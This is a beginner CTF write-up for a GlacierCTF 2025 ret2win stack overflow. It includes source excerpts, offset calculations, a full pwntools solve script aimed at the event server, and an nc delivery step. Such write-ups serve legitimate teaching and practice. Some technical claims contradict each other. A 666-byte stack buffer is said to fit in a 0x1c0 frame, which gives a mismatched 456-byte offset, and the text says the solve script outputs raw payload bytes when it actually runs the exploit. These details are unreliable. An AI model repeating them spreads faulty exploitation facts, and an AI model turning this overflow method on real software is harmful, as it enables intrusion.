# Write-up_GlacierCTF 2025 Pwn Introductory pwn

This is a very classic “ret2win” stack‑overflow challenge.  
If you are new to pwn, this is a great first step.

Challenge summary
-----------------
- 64‑bit ELF, NX enabled, no stack canary, no PIE.
- Function `challenge()` reads **666 bytes** from stdin into a **stack buffer**.
- Function `win()` opens `/flag.txt` and prints the flag.
- Goal: **overflow the stack** in `challenge()` and make it return into `win()`.

Looking at the code
-------------------
Relevant parts of `main.c`:

```c
void win() {
  FILE *f = fopen("/flag.txt", "r");
  ...
}

void challenge() {
  char buf[666];                 // buffer lives on the stack
  printf("Enter your input now:\n");
  fread(buf, 1, 666, stdin);     // reads a lot of bytes into buf
}
```

Key idea:
- `buf` is on the **stack**, right before the saved base pointer (RBP) and saved return address (RIP).
- By sending more data than the buffer can safely hold, we can **overwrite the return address**.
- If we overwrite the return address with the address of `win()`, the program will jump there when `challenge()` returns.

Finding the offset to RIP
-------------------------
From the compiled binary (`objdump` / `gdb`), we learn:
- The stack frame reserves `0x1c0` bytes for local variables (our buffer).
- After that comes saved RBP: `8` bytes.
- Then comes saved RIP (the return address).

So the offset from the start of `buf` to the return address is:

```text
0x1c0 (buffer) + 0x8 (saved RBP) = 0x1c8 bytes = 456 bytes
```

Any bytes after the first 456 will start overwriting the return address.

Choosing the return address
---------------------------
We want to jump to `win()`. Using a tool like `nm`, `objdump`, or `pwntools`:

```text
win() is at 0x4011d6
```

Because this is a 64‑bit binary, we need to write this address in **little‑endian** using `p64(0x4011d6)` in Python.

Final payload layout
--------------------
Putting it together:

```text
[ 456 bytes of padding ] [ 8‑byte address of win() ] [ optional junk until 666 bytes ]
```

In Python, using `pwntools`:

```python
offset = 0x1c0 + 8              # 456
payload = b"A" * offset         # fill buffer and saved RBP
payload += p64(elf.sym.win)     # overwrite RIP with win()
payload = payload.ljust(666, b"C")  # pad to full fread size (not strictly required)
```

Solve script (pwntools)
-----------------------
The repository now includes a small helper script: `solve.py`.

Usage:
- Local test (if you have a matching local setup):  
  `python3 solve.py`
- Remote (official challenge server):  
  `python3 solve.py REMOTE`

Content of `solve.py`:

```python
from pwn import *

# Change these if the remote host/port differ
HOST = "challs.glacierctf.com"
PORT = 13388


def build_payload(elf):
    """
    Build the overflow payload:
    - 456 bytes of padding
    - then the address of win()
    - optionally padded out to 666 bytes
    """
    offset = 0x1c0 + 8  # buffer (0x1c0) + saved RBP (8)

    payload = b"A" * offset
    payload += p64(elf.sym.win)

    # fread reads 666 bytes; padding helps keep things simple
    payload = payload.ljust(666, b"C")
    return payload


def main():
    context.binary = elf = ELF("./challenge", checksec=False)

    if args.REMOTE:
        io = remote(HOST, PORT)
    else:
        # For local testing: make sure ./challenge exists and (ideally) flag is in /flag.txt
        io = process(elf.path)

    payload = build_payload(elf)

    # Program prints a prompt, then waits for our input
    io.recvuntil(b"Enter your input now:\n")
    io.send(payload)

    # Print everything the program sends back (should include the flag)
    print(io.recvall().decode(errors="ignore"))


if __name__ == "__main__":
    main()
```

Manual exploitation with nc (optional)
--------------------------------------
If you don’t want to use pwntools, you can:

1. Use a short Python script to generate the raw payload into a file:

   ```bash
   python3 solve.py LOCAL > payload.bin
   ```

   (Or write a tiny generator that only prints the bytes.)

2. Send it with netcat:

   ```bash
   nc challs.glacierctf.com 13388 < payload.bin
   ```

Result
------
- The exploit makes `challenge()` return into `win()` and prints the flag.
- Example flag from the event: `gctf{3097324b_w3lc0me_t0_pwn_e1dab08a}`
